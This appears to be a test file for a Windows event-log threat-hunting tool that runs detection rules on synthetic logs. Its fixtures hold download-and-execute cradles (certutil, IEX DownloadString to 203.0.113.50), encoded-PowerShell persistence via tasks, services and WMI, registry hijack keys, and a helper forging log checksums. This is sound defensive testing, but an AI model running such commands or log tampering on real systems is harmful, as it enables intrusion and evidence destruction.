"""Evidence locations, time handling, persistence events and damaged files. Every log here is synthetic,
written by tests/evtxwriter.py."""

import shutil
import struct
import tempfile
import zlib
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

from evtxwriter import Ev, write_evtx

from evtxhunter.evtx import Event, build_event, read_events
from evtxhunter.hunter import hunt
from evtxhunter.rules import load_builtin

T0 = datetime(2026, 10, 30, 21, 0, 0, tzinfo=timezone.utc)


class TempDir(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp())

    def tearDown(self):
        shutil.rmtree(self.dir, ignore_errors=True)

    def write(self, events, name="Security.evtx", **kw):
        path = self.dir / name
        write_evtx(path, events, **kw)
        return path


class Evidence(TempDir):
    def test_every_event_and_finding_points_at_its_record(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": "certutil -urlcache -f http://x/t",
                                                                 "SubjectUserName": "u" * 200})
                  for i in range(1, 400)]
        path = self.write(events)
        raw = path.read_bytes()
        got = list(read_events(str(path)))
        self.assertEqual(len(got), 399)
        self.assertGreater(got[-1].offset, 0x11000)              # spans more than one chunk
        for e in got:
            self.assertEqual(raw[e.offset:e.offset + 4], b"**\0\0")
            self.assertEqual(struct.unpack_from("<Q", raw, e.offset + 8)[0], e.record_id)
            self.assertEqual(e.time_source, "event_time")
            self.assertEqual(e.written, e.time)
        findings, _ = hunt([path], load_builtin())
        f = next(f for f in findings if f.rule_id == "lolbin-certutil-download")
        self.assertEqual(f.count, 399)                             # folded into one finding ...
        self.assertEqual(len(f.record_offsets), len(f.record_ids))  # ... whose evidence lists stay aligned
        self.assertEqual(len(f.record_ids), 100)
        by_id = {e.record_id: e.offset for e in got}
        self.assertEqual(f.record_offsets, [by_id[i] for i in f.record_ids])
        self.assertEqual(f.time_source, "event_time")

    def test_hidden_records_have_their_own_offset(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": f"cmd /c echo {i}"}) for i in range(1, 6)]
        path = self.write(events, hide={3})
        raw = path.read_bytes()
        hidden = next(e for e in read_events(str(path)) if e.recovered)
        self.assertEqual(hidden.record_id, 3)
        self.assertEqual(struct.unpack_from("<Q", raw, hidden.offset + 8)[0], 3)

    def test_without_a_system_time_the_record_time_is_used_and_says_so(self):
        e = build_event([], [], 7, T0)
        self.assertEqual((e.time, e.time_source), (T0, "record_written"))
        self.assertIsNone(build_event([], [], 7, None).time_source)


def records(raw: bytes) -> list[int]:
    return [m for m in range(0x1200, len(raw), 8) if raw[m:m + 4] == b"**\0\0"]


def recrc(b: bytearray, chunk: int = 0x1000) -> None:
    """Recompute a chunk's checksums the way a careful tamperer would."""
    free = struct.unpack_from("<I", b, chunk + 0x30)[0]
    struct.pack_into("<I", b, chunk + 0x34, zlib.crc32(bytes(b[chunk + 0x200:chunk + free])) & 0xFFFFFFFF)
    struct.pack_into("<I", b, chunk + 0x7C, zlib.crc32(bytes(b[chunk:chunk + 0x78] + b[chunk + 0x80:chunk + 0x200]))
                     & 0xFFFFFFFF)


class Time(TempDir):
    def test_time_steps_backwards_are_counted_in_record_id_order(self):
        times = [0, 10, 20, 5, 30, 31, 3600 * 5, 40]               # two steps back: 20 -> 5, 5h -> 40s
        path = self.write([Ev(i + 1, T0 + timedelta(seconds=t), 4624, data={"TargetUserName": "u"})
                           for i, t in enumerate(times)])
        _, stats = hunt([path], load_builtin())
        st = stats[0]
        self.assertEqual(st.backward_steps, 2)
        self.assertEqual(st.largest_backward_steps, [(7, 8, 3600 * 5 - 40), (3, 4, 15)])
        self.assertTrue(st.intact)                                # normal on real machines: not an integrity problem

    def test_an_event_time_that_differs_from_the_record_header_is_reported(self):
        path = self.write([Ev(i, T0 + timedelta(seconds=i), 4624, data={"TargetUserName": "u"}) for i in range(1, 6)])
        b = bytearray(path.read_bytes())
        rec = records(b)[2]                                       # record 3: move its header time back one hour
        ft = struct.unpack_from("<Q", b, rec + 16)[0]
        struct.pack_into("<Q", b, rec + 16, ft - 3600 * 10_000_000)
        recrc(b)
        path.write_bytes(bytes(b))
        findings, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].time_mismatches, [3])
        self.assertFalse(stats[0].intact)
        f = next(f for f in findings if f.rule_id == "time-mismatch")
        self.assertEqual((f.level, f.record_ids), ("medium", [3]))
        self.assertEqual(stats[0].bad_checksums, [])              # the checksums were forged: this check still sees it

    def test_forwarded_events_keep_the_source_machine_time(self):
        path = self.write([Ev(i, T0, 4624, channel="ForwardedEvents", data={"TargetUserName": "u"})
                           for i in range(1, 4)], name="ForwardedEvents.evtx")
        b = bytearray(path.read_bytes())
        struct.pack_into("<Q", b, records(b)[1] + 16, 0x01DD000000000000)
        recrc(b)
        path.write_bytes(bytes(b))
        _, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].time_mismatches, [])


def header_fix(b: bytearray) -> None:
    struct.pack_into("<I", b, 0x7C, zlib.crc32(bytes(b[:0x78])) & 0xFFFFFFFF)


class ReviewFixes(TempDir):
    """Fixes from the independent review of units 01-04."""

    def test_folded_evidence_names_the_file_of_each_record(self):
        ev = Ev(10, T0, 4688, data={"CommandLine": "certutil -urlcache -f http://x/t", "SubjectUserName": "a"})
        a = self.write([ev], name="Security.evtx")
        (self.dir / "copy").mkdir()
        b = self.dir / "copy" / "Security.evtx"
        write_evtx(b, [ev])
        findings, _ = hunt([a, b], load_builtin())
        f = next(f for f in findings if f.rule_id == "lolbin-certutil-download")
        self.assertEqual(f.count, 2)
        self.assertEqual(f.record_files, [str(a), str(b)])
        for path, off, rid in zip(f.record_files, f.record_offsets, f.record_ids):
            raw = Path(path).read_bytes()
            self.assertEqual(struct.unpack_from("<Q", raw, off + 8)[0], rid)

    def test_one_record_claiming_forwarded_events_is_still_checked(self):
        path = self.write([Ev(i, T0 + timedelta(seconds=i), 4624, data={"TargetUserName": "u"}) for i in range(1, 4)]
                          + [Ev(4, T0, 4624, channel="ForwardedEvents", data={"TargetUserName": "u"})])
        b = bytearray(path.read_bytes())
        struct.pack_into("<Q", b, records(b)[3] + 16, 0x01DD000000000000)
        recrc(b)
        path.write_bytes(bytes(b))
        _, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].time_mismatches, [4])

    def test_records_cut_from_the_end_with_the_header_fixed_up(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": f"cmd /c echo {i}", "SubjectUserName": "u" * 60})
                  for i in range(1, 500)]
        raw = bytearray(self.write(events).read_bytes())
        chunks = struct.unpack_from("<H", raw, 0x2A)[0]
        self.assertGreaterEqual(chunks, 3)
        cut = bytearray(raw[:0x1000 + 2 * 0x10000])               # drop the last chunk ...
        struct.pack_into("<H", cut, 0x2A, 2)                      # ... and lower the chunk count to match
        header_fix(cut)
        path = self.dir / "cut.evtx"
        path.write_bytes(bytes(cut))
        findings, stats = hunt([path], load_builtin())
        st = stats[0]
        self.assertEqual(st.bad_checksums, [])
        self.assertEqual(len(st.truncated), 1)
        self.assertIn("next record id is 500", st.truncated[0])
        self.assertIn("log-truncated", {f.rule_id for f in findings})

    def test_a_dirty_header_that_lags_behind_is_not_truncation(self):
        events = [Ev(i, T0 + timedelta(seconds=i), 4624, data={"TargetUserName": "u"}) for i in range(1, 50)]
        b = bytearray(self.write(events).read_bytes())
        struct.pack_into("<I", b, 0x78, 1)                        # dirty: Windows had not flushed the header ...
        struct.pack_into("<Q", b, 0x18, 20)                       # ... so its next record id is behind the records
        header_fix(b)
        path = self.dir / "live.evtx"
        path.write_bytes(bytes(b))
        _, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].truncated, [])
        self.assertTrue(stats[0].intact)


PS = "Microsoft-Windows-PowerShell"
PS_LOG = "Microsoft-Windows-PowerShell/Operational"


def part(rid, num, total, text, block="{0f0f0f0f-1111-2222-3333-444444444444}", at=0):
    return Ev(rid, T0 + timedelta(seconds=at), 4104, provider=PS, channel=PS_LOG,
              data={"MessageNumber": num, "MessageTotal": total, "ScriptBlockText": text, "ScriptBlockId": block,
                    "Path": ""})


class ScriptBlockParts(TempDir):
    """Synthetic 4104 events split the way PowerShell splits long script blocks."""

    def test_a_cradle_cut_across_parts_is_found_once_joined(self):
        path = self.write([part(1, 1, 2, "$x = 1; IEX (New-Object Net.WebC"),
                           part(2, 2, 2, "lient).DownloadString('http://203.0.113.50/s.ps1')", at=1)],
                          name="PowerShell.evtx")
        findings, stats = hunt([path], load_builtin())
        f = next(f for f in findings if f.rule_id == "ps-download-and-execute")
        self.assertEqual(f.record_ids, [1, 2])
        self.assertEqual(len(f.record_offsets), 2)
        self.assertIn("reassembled from 2 parts", f.summary)
        self.assertEqual(stats[0].incomplete_script_blocks, [])

    def test_a_rule_that_fired_on_a_part_is_not_repeated_for_the_whole(self):
        cradle = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/s.ps1')"
        path = self.write([part(1, 1, 2, cradle), part(2, 2, 2, "Write-Output done", at=1)], name="PowerShell.evtx")
        findings, _ = hunt([path], load_builtin())
        hits_ = [f for f in findings if f.rule_id == "ps-download-and-execute"]
        self.assertEqual([f.record_ids for f in hits_], [[1]])

    def test_missing_parts_are_reported(self):
        path = self.write([part(1, 1, 3, "a"), part(2, 3, 3, "c", at=1),
                           part(3, 1, 2, "x", block="{b}", at=2), part(4, 2, 2, "y", block="{b}", at=3)],
                          name="PowerShell.evtx")
        findings, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].incomplete_script_blocks, [{
            "script_block_id": "{0f0f0f0f-1111-2222-3333-444444444444}", "computer": "WS01.corp.example",
            "channel": PS_LOG, "parts_read": [1, 3], "parts_total": 3, "record_ids": [1, 2], "too_large": False}])
        f = next(f for f in findings if f.rule_id == "scriptblock-incomplete")
        self.assertEqual((f.level, f.record_ids), ("low", [1, 2]))
        self.assertTrue(stats[0].intact)                          # rollover is normal: a lead, not damage

    def test_a_huge_block_is_not_joined(self):
        import evtxhunter.hunter as h
        old, h.MAX_BLOCK_CHARS = h.MAX_BLOCK_CHARS, 10
        try:
            path = self.write([part(1, 1, 2, "0123456789"), part(2, 2, 2, "abcdef", at=1)], name="PowerShell.evtx")
            _, stats = hunt([path], load_builtin())
        finally:
            h.MAX_BLOCK_CHARS = old
        self.assertEqual(stats[0].incomplete_script_blocks[0]["too_large"], True)

    def test_open_sets_share_a_cap_per_log(self):
        import evtxhunter.hunter as h
        old, h.MAX_LOG_CHARS = h.MAX_LOG_CHARS, 25
        try:                                       # three sets of 10 characters each, none complete yet
            evs = [part(i, 1, 2, "0123456789", block=f"{{b{i}}}", at=i) for i in range(1, 4)]
            evs += [part(i + 3, 2, 2, "x", block=f"{{b{i}}}", at=i + 3) for i in range(1, 4)]
            path = self.write(evs, name="PowerShell.evtx")
            findings, stats = hunt([path], load_builtin())
        finally:
            h.MAX_LOG_CHARS = old
        blocks = stats[0].incomplete_script_blocks
        self.assertEqual([(b["script_block_id"], b["too_large"]) for b in blocks], [("{b3}", True)])
        joined = [f for f in findings if "reassembled" in f.summary]
        self.assertEqual(joined, [])                 # no rule matches "0123456789x"; the other two were joined

    def test_a_part_seen_again_after_its_set_was_joined_is_not_incomplete(self):
        path = self.write([part(1, 1, 2, "a"), part(2, 2, 2, "b", at=1), part(3, 1, 2, "a", at=2)],
                          name="PowerShell.evtx")
        _, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].incomplete_script_blocks, [])

    def test_parts_without_an_id_are_not_joined(self):
        cradle = ["IEX (New-Object Net.WebC", "lient).DownloadString('http://203.0.113.50/s.ps1')"]
        path = self.write([part(1, 1, 2, cradle[0], block=""), part(2, 2, 2, cradle[1], block="", at=1)],
                          name="PowerShell.evtx")
        findings, stats = hunt([path], load_builtin())
        self.assertNotIn("ps-download-and-execute", [f.rule_id for f in findings])
        self.assertEqual(stats[0].incomplete_script_blocks, [])


PS7, PS7_LOG = "PowerShellCore", "PowerShellCore/Operational"


def part7(rid, num, total, text, block="{0f0f0f0f-1111-2222-3333-444444444444}", at=0):
    return Ev(rid, T0 + timedelta(seconds=at), 4104, provider=PS7, channel=PS7_LOG,
              data={"MessageNumber": num, "MessageTotal": total, "ScriptBlockText": text, "ScriptBlockId": block,
                    "Path": ""})


class PowerShell7ScriptBlocks(TempDir):
    """Synthetic PowerShellCore/Operational 4104 events, laid out as PowerShell 7's instrumentation manifest
    documents them (same fields as Windows PowerShell's 4104). No real PowerShell 7 log was available."""

    def test_a_cradle_cut_across_powershell7_parts_is_found(self):
        path = self.write([part7(1, 1, 2, "$x = 1; IEX (New-Object Net.WebClient).Download"),
                           part7(2, 2, 2, "String('http://203.0.113.50/s.ps1')", at=1)], name="PowerShellCore.evtx")
        findings, stats = hunt([path], load_builtin())
        f = next(f for f in findings if f.rule_id == "ps-download-and-execute")
        self.assertEqual(f.record_ids, [1, 2])
        self.assertIn("reassembled from 2 parts", f.summary)
        self.assertEqual(stats[0].incomplete_script_blocks, [])

    def test_a_single_powershell7_block_is_matched(self):
        path = self.write([part7(1, 1, 1, "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/s')")],
                          name="PowerShellCore.evtx")
        findings, _ = hunt([path], load_builtin())
        self.assertEqual([f.record_id for f in findings if f.rule_id == "ps-download-and-execute"], [1])

    def test_parts_from_the_two_channels_are_never_joined(self):
        path = self.write([part(1, 1, 2, "IEX (New-Object Net.WebClient).Download"),
                           part7(2, 2, 2, "String('http://203.0.113.50/s.ps1')", at=1)], name="Mixed.evtx")
        findings, stats = hunt([path], load_builtin())
        self.assertFalse([f for f in findings if f.rule_id == "ps-download-and-execute"])
        self.assertEqual(sorted((b["parts_read"], b["record_ids"], b["channel"])
                                for b in stats[0].incomplete_script_blocks),
                         [([1], [1], PS_LOG), ([2], [2], PS7_LOG)])


class Sysmon(unittest.TestCase):
    S = "Microsoft-Windows-Sysmon/Operational"

    def sysmon(self, event_id, data):
        return hits(event_id, data, self.S, "Microsoft-Windows-Sysmon")

    def test_registry_value_set(self):
        run = r"HKU\S-1-5-21-1-2-3-1001\Software\Microsoft\Windows\CurrentVersion\Run\Updater"
        self.assertEqual(self.sysmon(13, {"TargetObject": run, "Details": r"C:\Users\Public\u.exe"}), ["sysmon-run-key-set"])
        for target in (r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger",
                       r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit",
                       r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\notepad.exe\MonitorProcess"):
            self.assertEqual(self.sysmon(13, {"TargetObject": target}), ["sysmon-hijack-key-set"], target)
        for target in (r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\x.exe\GlobalFlag",
                       r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Runtime\x",
                       r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\ShellAppRuntime"):
            self.assertEqual(self.sysmon(13, {"TargetObject": target}), [], target)

    def test_hijack_regex_stays_linear(self):
        import time
        start = time.perf_counter()
        self.assertEqual(self.sysmon(13, {"TargetObject": "\\image file execution options\\" * 4000}), [])
        self.assertLess(time.perf_counter() - start, 2)

    def test_startup_folder_and_network(self):
        startup = r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\u.lnk"
        self.assertEqual(self.sysmon(11, {"TargetFilename": startup}), ["sysmon-startup-folder-file"])
        self.assertEqual(self.sysmon(11, {"TargetFilename": r"C:\Users\a\Desktop\u.lnk"}), [])
        self.assertEqual(self.sysmon(3, {"Image": r"C:\Windows\System32\mshta.exe", "DestinationIp": "203.0.113.50"}),
                         ["sysmon-lolbin-network"])
        self.assertEqual(self.sysmon(3, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"}), [])
        self.assertEqual(hits(3, {"Image": r"C:\Windows\System32\mshta.exe"}), [])   # Sysmon channel only

    def test_sysmon_process_creation_uses_the_4688_rules(self):
        self.assertEqual(self.sysmon(1, {"CommandLine": "certutil.exe -urlcache -f http://203.0.113.50/t.exe t.exe"}),
                         ["lolbin-certutil-download"])


class Memory(TempDir):
    def test_repeats_are_folded_as_found(self):
        import tracemalloc
        path = self.dir / "Security.evtx"
        write_evtx(path, [Ev(i, T0 + timedelta(seconds=i), 4688, data={
            "CommandLine": "certutil -urlcache -f http://x/t", "SubjectUserName": "a"}) for i in range(1, 5001)])
        rules = load_builtin()
        tracemalloc.start()
        try:
            found, _ = hunt([path], rules)
            peak = tracemalloc.get_traced_memory()[1]
        finally:
            tracemalloc.stop()
        self.assertEqual([f.count for f in found if f.rule_id == "lolbin-certutil-download"], [5000])
        # before: every hit was held until the end, plus Python lists of ids and times
        self.assertLess(peak, 2.5 * 2 ** 20, f"{peak / 2 ** 20:.1f} MB")         # was 4.9 MB, now 1.1 MB


class Deterministic(TempDir):
    def test_output_does_not_depend_on_the_order_logs_are_named_in(self):
        import io
        from contextlib import redirect_stdout

        from demo_story import build_story

        from evtxhunter import cli
        build_story(self.dir)
        ev = Ev(5, T0, 4688, data={"CommandLine": "certutil -urlcache -f http://x/t", "SubjectUserName": "a"})
        for name in ("A.evtx", "B.evtx"):                          # one finding folded across two logs
            write_evtx(self.dir / name, [ev])
        logs = sorted(str(p) for p in self.dir.glob("*.evtx"))

        def run(paths):
            buf = io.StringIO()
            with redirect_stdout(buf):
                cli.main(["--json", *paths])
            return buf.getvalue()
        first = run(logs)
        self.assertEqual(first, run(logs))
        self.assertEqual(first, run(list(reversed(logs))))
        self.assertEqual(first, run([str(self.dir)]))


class Damaged(TempDir):
    """A damaged log gives what can be read plus a named problem, never a silent clean result."""

    def big_log(self):
        return self.write([Ev(i, T0 + timedelta(seconds=i), 4688, data={"CommandLine": f"cmd /c echo {i}",
                                                                         "SubjectUserName": "u" * 60})
                           for i in range(1, 500)])

    def test_truncated_inside_a_chunk(self):
        path = self.big_log()
        raw = path.read_bytes()
        self.assertGreaterEqual(len(raw), 0x1000 + 2 * 0x10000)
        path.write_bytes(raw[:0x1000 + 0x10000 + 3000])
        findings, stats = hunt([path], load_builtin())
        st = stats[0]
        self.assertGreater(st.events, 0)
        chunks = struct.unpack_from("<H", raw, 0x2A)[0]
        self.assertEqual(st.truncated[:2], ["chunk 1 cut short: the file ends 3000 bytes into it",
                                            f"the header lists {chunks} chunks, the file holds 2"])
        self.assertEqual(len(st.truncated), 3)
        self.assertIn("are missing from the end", st.truncated[2])  # and the header's next record id agrees
        self.assertFalse(st.intact)
        self.assertIn("log-truncated", {f.rule_id for f in findings})

    def test_truncated_at_a_chunk_boundary_and_inside_a_chunk_header(self):
        raw = self.big_log().read_bytes()
        chunks = struct.unpack_from("<H", raw, 0x2A)[0]
        self.assertGreaterEqual(chunks, 2)
        for cut, want in ((0x1000 + 0x10000, f"the header lists {chunks} chunks, the file holds 1"),
                          (0x1000 + 0x10000 + 100, "chunk 1 cut short: the file ends 100 bytes into it"),
                          (0x800, "file header cut short: 2048 of 4096 bytes")):
            with self.subTest(cut=cut):
                path = self.dir / "cut.evtx"
                path.write_bytes(raw[:cut])
                _, stats = hunt([path], load_builtin())
                self.assertIn(want, stats[0].truncated)
                self.assertFalse(stats[0].intact)

    def test_bad_chunk_checksums(self):
        path = self.big_log()
        b = bytearray(path.read_bytes())
        b[0x1000 + 0x10] ^= 0xFF                                  # chunk 0 header: last record number
        b[0x11000 + 0x400] ^= 0xFF                                # chunk 1 records
        path.write_bytes(bytes(b))
        findings, stats = hunt([path], load_builtin())
        # the damaged number no longer counts the chunk's records either
        self.assertEqual(stats[0].bad_checksums, ["chunk 0 header", "chunk 0 record count", "chunk 1 records"])
        self.assertIn("checksum-mismatch", {f.rule_id for f in findings})
        self.assertGreater(stats[0].events, 400)                  # the rest is still read

    def test_dirty_file_header(self):
        path = self.big_log()
        b = bytearray(path.read_bytes())
        struct.pack_into("<I", b, 0x78, 1)                        # flags are outside the header checksum
        path.write_bytes(bytes(b))
        _, stats = hunt([path], load_builtin())
        st = stats[0]
        self.assertTrue(st.dirty)
        self.assertEqual((st.events, st.bad_checksums, st.truncated), (499, [], []))
        self.assertTrue(st.intact)                                # a log copied while in use: normal, but shown
        b[0x20] ^= 0xFF                                           # a byte the header checksum does cover
        path.write_bytes(bytes(b))
        _, stats = hunt([path], load_builtin())
        self.assertEqual(stats[0].bad_checksums, ["file header"])
        self.assertEqual(stats[0].events, 499)

    def test_random_damage_never_crashes_or_hangs(self):
        import random
        import time
        raw = self.big_log().read_bytes()
        rng = random.Random(4242)
        started = time.monotonic()
        for i in range(60):
            b = bytearray(raw[:rng.randrange(0x1000, len(raw))] if i % 3 == 0 else raw)
            for _ in range(rng.randrange(1, 60)):
                b[rng.randrange(0x1000, len(b))] = rng.randrange(256)
            path = self.dir / "fuzz.evtx"
            path.write_bytes(bytes(b))
            hunt([path], load_builtin())
        self.assertLess(time.monotonic() - started, 120)


RULES = load_builtin()


def hits(event_id, data, channel="Security", provider="Microsoft-Windows-Security-Auditing"):
    e = Event(1, event_id, provider, channel, "WS01", T0, data=data)
    return sorted(r.id for r in RULES if r.matches(e))


class Persistence(unittest.TestCase):
    TASK_BAD = "<Exec><Command>powershell.exe</Command><Arguments>-w hidden -enc AAAA</Arguments></Exec>"
    TASK_OK = "<Exec><Command>C:\\Program Files\\Vendor\\upd.exe</Command></Exec>"
    TASK_WINDOWS = ("<Exec><Command>%windir%\\system32\\rundll32.exe</Command><Arguments>"
                    "%windir%\\system32\\shell32.dll,Control_RunDLL</Arguments></Exec>")

    def test_scheduled_task_created_and_updated(self):
        self.assertEqual(hits(4698, {"TaskName": "\\U", "TaskContent": self.TASK_BAD}), ["scheduled-task-suspicious"])
        self.assertEqual(hits(4702, {"TaskName": "\\U", "TaskContentNew": self.TASK_BAD}),
                         ["scheduled-task-updated-suspicious"])
        self.assertEqual(hits(4702, {"TaskName": "\\U", "TaskContentNew": self.TASK_OK}), ["scheduled-task-updated"])
        self.assertEqual(hits(4702, {"TaskName": "\\U", "TaskContentNew": self.TASK_WINDOWS}), ["scheduled-task-updated"])

    def test_service_installs_in_both_logs(self):
        self.assertEqual(hits(4697, {"ServiceName": "x", "ServiceFileName": "%COMSPEC% /c powershell -enc AAAA"}),
                         ["service-suspicious-security"])
        self.assertEqual(hits(4697, {"ServiceName": "x", "ServiceFileName": "C:\\Windows\\System32\\drivers\\x.sys"}),
                         ["service-installed-security"])
        self.assertEqual(hits(7045, {"ServiceName": "x", "ImagePath": "C:\\Users\\Public\\s.exe"}, channel="System",
                              provider="Service Control Manager"), ["service-suspicious-imagepath"])

    def test_wmi_permanent_consumers(self):
        wmi = "Microsoft-Windows-WMI-Activity/Operational"
        cmd = {"Namespace": "//./root/subscription", "ESS": "Evil",
               "CONSUMER": 'CommandLineEventConsumer="Evil"',
               "PossibleCause": 'Binding EventFilter: instance of __EventFilter { Query = "SELECT * FROM '
                                '__InstanceModificationEvent"; }; Perm. Consumer: instance of CommandLineEventConsumer '
                                '{ CommandLineTemplate = "powershell -enc AAAA"; };'}
        log = {"Namespace": "//./root/subscription", "ESS": "SCM Event Log Filter",
               "CONSUMER": 'NTEventLogEventConsumer="SCM Event Log Consumer"', "PossibleCause": "Binding EventFilter: ..."}
        self.assertEqual(hits(5861, cmd, wmi, "Microsoft-Windows-WMI-Activity"), ["wmi-consumer-command"])
        self.assertEqual(hits(5861, log, wmi, "Microsoft-Windows-WMI-Activity"), ["wmi-permanent-subscription"])
        self.assertEqual(hits(5861, cmd, "Security"), [])          # the channel must match too

    def test_process_creation_task_update_and_log_clearing_end_to_end(self):
        with tempfile.TemporaryDirectory() as d:
            path = Path(d, "Security.evtx")
            write_evtx(path, [
                Ev(1, T0, 4688, data={"CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.50/t.exe t.exe",
                                      "SubjectUserName": "a"}),
                Ev(2, T0 + timedelta(seconds=5), 4702, data={"TaskName": "\\U", "TaskContentNew": self.TASK_BAD,
                                                              "SubjectUserName": "a"}),
                Ev(3, T0 + timedelta(seconds=9), 1102, provider="Microsoft-Windows-Eventlog",
                   data={"SubjectUserName": "a", "SubjectDomainName": "WS01"})])
            findings, _ = hunt([path], RULES)
        by = {f.rule_id: f for f in findings}
        for rid, record in (("lolbin-certutil-download", 1), ("scheduled-task-updated-suspicious", 2),
                            ("security-log-cleared", 3)):
            self.assertEqual(by[rid].record_ids, [record])
            self.assertEqual(len(by[rid].record_offsets), 1)
        self.assertEqual(by["scheduled-task-updated-suspicious"].mitre, ("T1053.005",))


if __name__ == "__main__":
    unittest.main()
